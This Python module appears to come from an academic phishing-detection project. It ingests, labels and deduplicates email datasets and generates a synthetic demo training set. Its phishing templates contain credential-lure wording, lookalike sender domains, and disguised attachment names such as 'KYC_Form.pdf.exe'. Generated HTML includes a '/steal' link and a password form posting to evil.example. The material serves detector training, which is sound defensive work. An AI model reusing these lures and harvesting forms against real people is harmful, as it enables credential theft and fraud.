"""Dataset ingestion, schema normalization, deduplication, leak-free splitting, and synthetic demo dataset."""

from __future__ import annotations

import hashlib
import random
from pathlib import Path
from typing import Any, Dict, List, Tuple

import pandas as pd

from src.config import DATASETS_DIR, ensure_runtime_dirs
from src.email_parser import parse_csv_bytes, parse_eml_bytes, parse_json_bytes
from src.models_schema import EmailRecord

PUBLIC_DATASET_CATALOG: List[Dict[str, str]] = [
    {
        "name": "Enron Email Corpus (CMU)",
        "type": "Legitimate / Corporate Baseline",
        "source_url": "https://www.cs.cmu.edu/~enron/",
        "license": "Public domain / research use (check CMU distribution notice)",
        "format": "Maildir / EML / CSV derivatives",
    },
    {
        "name": "Nazario Phishing Corpus",
        "type": "Phishing Emails",
        "source_url": "https://monkey.org/~jose/phishing/",
        "license": "Research/educational use (verify current terms before redistribution)",
        "format": "mbox / EML",
    },
    {
        "name": "Apache SpamAssassin Public Corpus",
        "type": "Spam / Ham / Phishing-adjacent",
        "source_url": "https://spamassassin.apache.org/old/publiccorpus/",
        "license": "Apache / Public corpus for research",
        "format": "EML-like raw RFC 5322 files",
    },
    {
        "name": "Digital Corpora Email Scenarios",
        "type": "Digital Forensics Case Evidence",
        "source_url": "https://digitalcorpora.org/",
        "license": "Open research/education (verify per scenario)",
        "format": "EML / PST / Disk Images",
    },
    {
        "name": "CEAS 2008 / Kaggle Phishing Email Datasets",
        "type": "Labeled Phishing & Legitimate",
        "source_url": "https://www.kaggle.com/datasets (search: phishing email dataset)",
        "license": "Varies by dataset (commonly CC BY 4.0 / CC0 — verify before bundling)",
        "format": "CSV / JSON",
    },
]

POSITIVE_LABELS = {"1", "true", "yes", "phishing", "phish", "spam", "malicious", "spoofed", "fraud"}
NEGATIVE_LABELS = {"0", "false", "no", "legit", "legitimate", "ham", "benign", "safe", "normal"}


def normalize_binary_label(raw_label: Any) -> int | None:
    if raw_label is None:
        return None
    s = str(raw_label).strip().lower()
    if s in POSITIVE_LABELS:
        return 1
    if s in NEGATIVE_LABELS:
        return 0
    return None


def deduplicate_labeled_records(records: List[Tuple[EmailRecord, int]]) -> Tuple[List[Tuple[EmailRecord, int]], int]:
    """Remove duplicate messages by normalized sender+subject+body hash to prevent train/test leakage."""
    seen = set()
    unique: List[Tuple[EmailRecord, int]] = []
    removed = 0
    for rec, lbl in records:
        key_src = f"{rec.sender_email.lower()}|{rec.subject.strip().lower()}|{(rec.body_plain or rec.body_html).strip().lower()[:600]}"
        digest = hashlib.sha256(key_src.encode("utf-8", errors="ignore")).hexdigest()
        if digest in seen:
            removed += 1
            continue
        seen.add(digest)
        unique.append((rec, lbl))
    return unique, removed


def load_labeled_dataset_bytes(raw_bytes: bytes, filename: str) -> Tuple[List[Tuple[EmailRecord, int]], Dict[str, Any]]:
    """Ingest labeled CSV, JSON, or EML dataset bytes for model training (kept separate from evidence)."""
    ext = Path(filename).suffix.lower()
    if ext == ".csv":
        emails = parse_csv_bytes(raw_bytes, filename, evidence_id="TRAINING_DATA")
    elif ext == ".json":
        emails = parse_json_bytes(raw_bytes, filename, evidence_id="TRAINING_DATA")
    elif ext == ".eml":
        emails = [parse_eml_bytes(raw_bytes, filename, evidence_id="TRAINING_DATA")]
    else:
        raise ValueError(f"Unsupported training dataset format '{ext}'. Use .csv, .json, or .eml.")

    labeled: List[Tuple[EmailRecord, int]] = []
    dropped_unlabeled = 0
    for rec in emails:
        norm = normalize_binary_label(rec.ground_truth_label)
        if norm is None:
            dropped_unlabeled += 1
            continue
        labeled.append((rec, norm))

    deduped, duplicates_removed = deduplicate_labeled_records(labeled)
    stats = {
        "filename": filename,
        "total_rows": len(emails),
        "labeled_rows": len(labeled),
        "dropped_unlabeled": dropped_unlabeled,
        "duplicates_removed": duplicates_removed,
        "usable_rows": len(deduped),
        "phishing_count": sum(1 for _, l in deduped if l == 1),
        "legitimate_count": sum(1 for _, l in deduped if l == 0),
    }
    return deduped, stats


def generate_synthetic_demo_dataset(output_path: Path | None = None, n_per_class: int = 80, seed: int = 42) -> Path:
    """
    Generate a clearly labeled SYNTHETIC demonstration training CSV for offline academic testing.
    NOT derived from private emails; results on synthetic data must NOT be cited as real-world benchmark accuracy.
    """
    ensure_runtime_dirs()
    rng = random.Random(seed)
    out_file = output_path or (DATASETS_DIR / "synthetic_demo_training_dataset.csv")

    legit_senders = [
        ("Academic Affairs", "affairs@university.edu", "university.edu"),
        ("Library Notices", "noreply@library.edu", "library.edu"),
        ("HR Team", "hr@northstar-tech.org", "northstar-tech.org"),
        ("GitHub", "notifications@github.com", "github.com"),
        ("Project Mentor", "dr.patel@forensics-lab.edu", "forensics-lab.edu"),
        ("IT Service Desk", "helpdesk@northstar-tech.org", "northstar-tech.org"),
        ("Finance Dept", "billing@acme-corp.com", "acme-corp.com"),
        ("Conference Chair", "chair@dfir-symposium.org", "dfir-symposium.org"),
    ]
    legit_subjects = [
        "Weekly project review meeting scheduled for {day}",
        "Course syllabus update for Semester {num}",
        "Monthly research reading group notes #{num}",
        "Approved travel reimbursement reference #{num}",
        "Repository pull request merged: module-{num}",
        "Library book due reminder ({day})",
        "Scheduled maintenance window on {day}",
        "Updated presentation template for seminar {num}",
    ]
    legit_bodies = [
        "Hello team, please find the agenda for our upcoming meeting on {day}. Let me know if you need any slides adjusted before we meet.",
        "Hi, the updated schedule and lecture notes are posted on the official portal at https://{dom}/portal/updates/{num}. No further action is needed.",
        "Thank you for submitting draft {num}. We will review the methodology section and share feedback during office hours.",
        "This is a routine summary of your completed ticket #{num}. Visit https://{dom}/help/{num} if you wish to add comments.",
        "Please bring the lab report printout to room {num} on {day}. Regards, {name}.",
    ]
    legit_attachments = ["", "", "", "meeting_notes.pdf", "agenda.docx", "results_table.csv", "diagram.png"]

    phish_templates = [
        ("PayPal Security", "alerts@paypa1-secure-verify.xyz", "security-check@gmail.com", "alert@bounce-mailer.top",
         "URGENT: Your PayPal account will be suspended within 24 hours",
         "Action required immediately! Unauthorized login detected. Sign in to verify your account and confirm your password at http://198.51.100.{ip}/paypal/login?verify=1",
         "fail", "fail", "fail", ""),
        ("Microsoft 365 Admin", "admin@micros0ft-auth-reset.click", "helpdesk@yahoo.com", "root@mailer-9921.xyz",
         "Final notice: Password expires today - verify mailbox now!",
         "Your mailbox storage is locked. Enter your password immediately at https://bit.ly/m365-verify-{num} to avoid account termination.",
         "fail", "none", "fail", "mailbox_update.html"),
        ("HDFC Bank Alerts", "support@hdfcbank-kyc-update.top", "kyc.team@outlook.com", "bounces@bulk-sms.info",
         "Urgent KYC action required - account locked",
         "Your bank account is temporarily restricted. Update your billing and enter your OTP and CVV here: http://hdfcbank.verify.secure-auth.portal-login.xyz/kyc/{num}",
         "softfail", "fail", "fail", "KYC_Form.pdf.exe"),
        ("Accounts Payable", "finance@docusign-invoice-pay.buzz", "billing@protonmail.com", "noreply@relay-84.work",
         "Overdue invoice #{num} - immediate wire transfer required",
         "Please review the attached overdue invoice and complete the wire transfer before 5 PM today. Confirm receipt urgently.",
         "fail", "fail", "none", "Invoice_{num}.docm"),
        ("IT Support", "it-desk@northstar-support-login.shop", "it.reset@gmail.com", "bounce@vps-771.tk",
         "Mandatory MFA reset - sign in below immediately",
         "We detected suspicious access. Log in below to reset your password and verify your identity: https://tinyurl.com/reset-mfa-{num}",
         "fail", "none", "fail", ""),
        ("DHL Express", "delivery@dhl-parcel-customs.link", "claims@mail.com", "mailer@dhl-notice.cfd",
         "Payment failed: customs fee due for shipment #{num}",
         "Your parcel is held at customs. Click http://203.0.113.{ip}/pay?redirect=https://evil.example/card to pay the small fee using your credit card.",
         "softfail", "fail", "fail", "shipping_label.zip"),
        ("Apple Support", "service@xn--pple-43d.support", "verify@icloud-help.xyz", "bounce@sender.gq",
         "Unauthorized transaction detected on your Apple ID",
         "Final notice! An unauthorized transaction of $499 was attempted. Confirm your password within 12 hours at https://apple-secure-check.xyz/signin/{num}",
         "fail", "fail", "fail", "receipt_{num}.scr"),
        ("HR Payroll", "payroll@bonus-disbursement-portal.rest", "payroll.hr@hotmail.com", "sender@mail-x.top",
         "Urgent: Confirm bank account details for bonus payout #{num}",
         "Please submit your updated bank account and login credentials using the attached form before midnight or your payout will be delayed.",
         "none", "fail", "fail", "Bonus_Details.xlsm"),
    ]

    days = ["Monday", "Tuesday", "Wednesday", "Thursday", "Friday"]
    rows = []

    for i in range(n_per_class):
        name, addr, dom = rng.choice(legit_senders)
        num = rng.randint(100, 999)
        day = rng.choice(days)
        subj = rng.choice(legit_subjects).format(day=day, num=num)
        body = rng.choice(legit_bodies).format(day=day, num=num, dom=dom, name=name)
        att = rng.choice(legit_attachments)
        rows.append({
            "email_id": f"SYN-LEG-{i+1:03d}",
            "from": f"{name} <{addr}>",
            "to": "analyst@university.edu",
            "reply_to": addr if rng.random() > 0.1 else f"replies@{dom}",
            "return_path": f"bounce@{dom}",
            "subject": subj,
            "date": f"Mon, {rng.randint(1,28):02d} Oct 2026 {rng.randint(8,18):02d}:{rng.randint(0,59):02d}:00 +0530",
            "message_id": f"<msg.{i}.{num}@{dom}>",
            "spf": "pass" if rng.random() > 0.08 else "neutral",
            "dkim": "pass" if rng.random() > 0.1 else "none",
            "dmarc": "pass" if rng.random() > 0.12 else "none",
            "received": f"from mail.{dom} ([192.0.2.{rng.randint(1,200)}]) by mx.university.edu with ESMTPS; Mon, 12 Oct 2026 10:15:00 +0530",
            "body": body,
            "body_html": "",
            "attachments": att,
            "label": "legitimate",
            "dataset_origin": "synthetic_demo",
        })

    for i in range(n_per_class):
        tpl = rng.choice(phish_templates)
        name, addr, reply_to, ret_path, subj_t, body_t, spf, dkim, dmarc, att_t = tpl
        num = rng.randint(100, 999)
        ip = rng.randint(10, 240)
        subj = subj_t.format(num=num)
        body = body_t.format(num=num, ip=ip)
        att = att_t.format(num=num)
        html = ""
        if rng.random() < 0.35:
            html = (
                f"<html><body><p>{body}</p>"
                f"<a href='http://198.51.100.{ip}/steal?id={num}'>https://www.paypal.com/security</a>"
                f"{'<form action=\"http://evil.example/post\"><input type=\"password\" name=\"pw\"></form>' if rng.random() < 0.4 else ''}"
                f"</body></html>"
            )
        rows.append({
            "email_id": f"SYN-PHI-{i+1:03d}",
            "from": f"{name} <{addr}>",
            "to": "target@university.edu",
            "reply_to": reply_to if rng.random() > 0.15 else addr,
            "return_path": ret_path,
            "subject": subj,
            "date": f"Tue, {rng.randint(1,28):02d} Oct 2026 {rng.randint(0,23):02d}:{rng.randint(0,59):02d}:00 +0000",
            "message_id": f"<bad-{i}-{num}>" if rng.random() < 0.3 else f"<id.{num}@unknown-{ip}.xyz>",
            "spf": spf,
            "dkim": dkim,
            "dmarc": dmarc,
            "received": f"from [{ip}.12.44.{rng.randint(2,250)}] by mx.university.edu with SMTP; Tue, 13 Oct 2026 03:22:00 +0000",
            "body": body,
            "body_html": html,
            "attachments": att,
            "label": "phishing",
            "dataset_origin": "synthetic_demo",
        })

    rng.shuffle(rows)
    df = pd.DataFrame(rows)
    df.to_csv(out_file, index=False, encoding="utf-8")
    return out_file
